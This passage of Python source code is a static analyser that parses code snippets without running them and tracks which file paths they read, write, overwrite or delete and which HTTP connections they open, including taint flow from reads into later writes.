    state.requests.pop(name, None)
    text = _const_str(value, state.strings)
    if text is not None:
        state.strings[name] = text
    if (argv := _python_argv(value, state)) is not None:
        state.argv[name] = argv
    if (request := _request_target(value, state)) is not None:
        state.requests[name] = request
    if isinstance(value, ast.Name):
        resolved = _py_resolve(value, state)
        if resolved in _PY_OPENERS or resolved == "open":
            state.openers[name] = resolved
        for mapping in (
            state.handles,
            state.read_handles,
            state.write_handles,
            state.archives,
            state.fds,
            state.connections,
            state.paths,
            state.http_clients,
        ):
            if value.id in mapping:
                mapping[name] = mapping[value.id]
    if not isinstance(value, ast.Call):
        return
    resolved_call = _py_resolve(value.func, state)
    if resolved_call in _PY_HTTP_CLIENTS:
        state.http_clients[name] = resolved_call
    opened = _opened_path(value, state)
    if opened:
        state.handles[name] = opened
        if resolved_call == "pathlib.Path":
            state.paths[name] = opened
        else:
            mode = _open_mode(value, state)
            if _mode_reads(mode):
                state.read_handles[name] = opened
            if _mode_writes(mode):
                state.write_handles[name] = opened
    if resolved_call == "zipfile.ZipFile":
        archive = _const_str(_call_arg_expr(value, 0, {"file"}), state.strings)
        if archive:
            state.archives[name] = archive
    descriptor = _os_open_path(value, state)
    if descriptor:
        state.fds[name] = descriptor
    if resolved_call in {
        "http.client.HTTPSConnection",
        "http.client.HTTPConnection",
        "HTTPSConnection",
        "HTTPConnection",
    }:
        host = _const_str(value.args[0], state.strings) if value.args else ""
        if host:
            scheme = "https" if "HTTPS" in resolved_call else "http"
            state.connections[name] = f"{scheme}://{host}/"


def _bind_import(state: _PyIo, alias: ast.alias) -> None:
    if alias.asname:
        state.imports[alias.asname] = alias.name
        return
    head = alias.name.split(".", 1)[0]
    state.imports[head] = head


def _child_io(state: _PyIo) -> _PyIo:
    return replace(
        state,
        imports=dict(state.imports),
        strings=dict(state.strings),
        handles=dict(state.handles),
        openers=dict(state.openers),
        fds=dict(state.fds),
        read_handles=dict(state.read_handles),
        write_handles=dict(state.write_handles),
        archives=dict(state.archives),
        tainted=dict(state.tainted),
        connections=dict(state.connections),
        paths=dict(state.paths),
        argv=dict(state.argv),
        http_clients=dict(state.http_clients),
        requests=dict(state.requests),
    )


def _exec_python(code: str, state: _PyIo, *, shares_scope: bool) -> None:
    try:
        program = ast.parse(code)
    except (SyntaxError, ValueError, RecursionError):
        return
    scope = state if shares_scope else _child_io(state)
    _walk_python(program.body, replace(scope, depth=state.depth + 1))


def _walk_python(body: list[ast.stmt], state: _PyIo) -> None:
    for statement in body:
        if isinstance(statement, ast.Import):
            for alias in statement.names:
                _bind_import(state, alias)
        elif isinstance(statement, ast.ImportFrom) and statement.level == 0:
            module = statement.module or ""
            for alias in statement.names:
                if alias.name == "*":
                    continue
                state.imports[alias.asname or alias.name] = (
                    f"{module}.{alias.name}" if module else alias.name
                )
        elif isinstance(statement, ast.Assign):
            before = len(state.reads)
            carried = (
                list(state.tainted.get(statement.value.id, ()))
                if isinstance(statement.value, ast.Name)
                else []
            )
            _scan_expr(statement.value, state)
            fresh = [item for item in state.reads[before:] if item]
            for target in statement.targets:
                _bind_python_name(target, statement.value, state)
                if isinstance(target, ast.Name) and (fresh or carried):
                    state.tainted[target.id] = fresh or carried
        elif isinstance(statement, ast.AnnAssign) and statement.value is not None:
            before = len(state.reads)
            _scan_expr(statement.value, state)
            fresh = [item for item in state.reads[before:] if item]
            _bind_python_name(statement.target, statement.value, state)
            if isinstance(statement.target, ast.Name) and fresh:
                state.tainted[statement.target.id] = fresh
        elif isinstance(statement, ast.Expr):
            _scan_expr(statement.value, state)
        elif isinstance(statement, (ast.FunctionDef, ast.AsyncFunctionDef)):
            _walk_python(statement.body, _child_io(state))
        elif isinstance(statement, (ast.For, ast.AsyncFor)):
            iterated = _read_open_expr(statement.iter, state)
            if iterated:
                state.reads.append(iterated)
            _scan_expr(statement.iter, state)
            _walk_python(statement.body, state)
            _walk_python(statement.orelse, state)
        elif isinstance(statement, (ast.While, ast.If)):
            _scan_expr(statement.test, state)
            _walk_python(statement.body, state)
            _walk_python(statement.orelse, state)
        elif isinstance(statement, (ast.With, ast.AsyncWith)):
            for item in statement.items:
                _scan_expr(item.context_expr, state)
                if item.optional_vars is not None:
                    _bind_python_name(item.optional_vars, item.context_expr, state)
            _walk_python(statement.body, state)
        elif isinstance(statement, ast.Try):
            _walk_python(statement.body, state)
            for handler in statement.handlers:
                _walk_python(handler.body, state)
            _walk_python(statement.orelse, state)
            _walk_python(statement.finalbody, state)
        else:
            for child in ast.iter_child_nodes(statement):
                if isinstance(child, ast.expr):
                    _scan_expr(child, state)


def _python_io(source: str) -> _PyIo:
    state = _PyIo({}, {}, {}, {}, {}, [], [])
    try:
        program = ast.parse(source)
    except (SyntaxError, ValueError, RecursionError):
        return state
    # Keep the evidence collected before an unusually deep expression.
    with suppress(RecursionError):
        _walk_python(program.body, state)
    return state


def _python_read_paths(source: str) -> Iterator[str]:
    """Paths a Python snippet reads without executing it.

    Counts a literal ``open`` / ``io.open`` / ``Path`` / ``FileIO`` call, a
    name bound to one of those, ``getattr`` of ``read`` / ``readline`` /
    ``readlines`` / ``read_text`` / ``read_bytes``, iteration of a read-mode
    file (``join``, ``list``, a ``for`` loop), ``os.open`` paired with
    ``os.read``, a string built with ``+``, ``shutil.copy*`` of a real file,
    and ``zipfile.ZipFile.write``. ``file://`` urlopen is a read. Nested
    function bodies count here; the destruction walk still ignores them.
    """
    yield from _python_io(source).reads


def shell_python_literal_writes(step: Step) -> Iterator[tuple[str, str]]:
    """``open(dest, "w").write(literal)`` pairs, including a secret from earlier."""
    for source in _python_sources(step):
        yield from _python_io(source).literal_writes


def _python_overwrite_path(
    call: ast.Call,
    imports: dict[str, str],
    paths: dict[str, str],
    objects: dict[str, str],
) -> str:
    """Path replaced by a top-level write, or empty when the call is not one."""
    func = call.func
    if isinstance(func, ast.Attribute) and func.attr in {"write_text", "write_bytes"}:
        return _path_object(func.value, imports, paths, objects) or ""
    if (
        isinstance(func, ast.Attribute)
        and func.attr in {"write", "writelines", "truncate"}
        and isinstance(func.value, ast.Call)
    ):
        written = _open_write_target(func.value, imports, paths)
        if written:
            return written
    if (
        isinstance(func, ast.Attribute)
        and func.attr == "close"
        and isinstance(func.value, ast.Call)
    ):
        return _open_write_target(func.value, imports, paths)
    if _callee(func, imports) in {"open", "io.open"}:
        return _open_write_target(call, imports, paths)
    if _python_name(func, imports) in _COPY_FUNCTIONS:
        source = _python_path(_nth_arg(call, 0, "src"), paths)
        if source in _NULL_DEVICE:
            return _python_path(_nth_arg(call, 1, "dst"), paths)
    return ""


def _python_effects(source: str) -> tuple[list[str], list[str]]:
    try:
        program = ast.parse(source)
    except (SyntaxError, ValueError, RecursionError):
        return [], []
    imports = {name: name for name in ("shutil", "os", "pathlib")}
    paths: dict[str, str] = {}
    objects: dict[str, str] = {}
    deletions: list[str] = []
    overwrites: list[str] = []
    for statement in program.body:
        if isinstance(statement, ast.Import):
            imports.update(
                (item.asname or item.name, item.name) for item in statement.names
            )
        elif isinstance(statement, ast.ImportFrom) and statement.level == 0:
            imports.update(
                (item.asname or item.name, f"{statement.module}.{item.name}")
                for item in statement.names
            )
        elif isinstance(statement, ast.Assign):
            value = statement.value
            path = _python_path(value, paths)
            obj = _path_object(value, imports, paths, objects)
            for target in statement.targets:
                if isinstance(target, ast.Name):
                    imports.pop(target.id, None)
                    paths[target.id] = obj if obj is not None else path
                    objects.pop(target.id, None)
                    if obj is not None:
                        objects[target.id] = obj
        elif isinstance(statement, ast.Expr) and isinstance(statement.value, ast.Call):
            call = statement.value
            if _python_name(call.func, imports) in _PATH_FUNCTIONS:
                arg = _call_arg(call, "path")
                obj = (
                    _path_object(arg, imports, paths, objects)
                    if arg is not None
                    else None
                )
                deletions.append(obj if obj is not None else _python_path(arg, paths))
            elif isinstance(call.func, ast.Attribute) and call.func.attr in {
                "unlink",
                "rmdir",
            }:
                obj = _path_object(call.func.value, imports, paths, objects)
                if obj is not None:
                    deletions.append(obj)
            written = _python_overwrite_path(call, imports, paths, objects)
            if written:
                overwrites.append(written)
    return deletions, overwrites
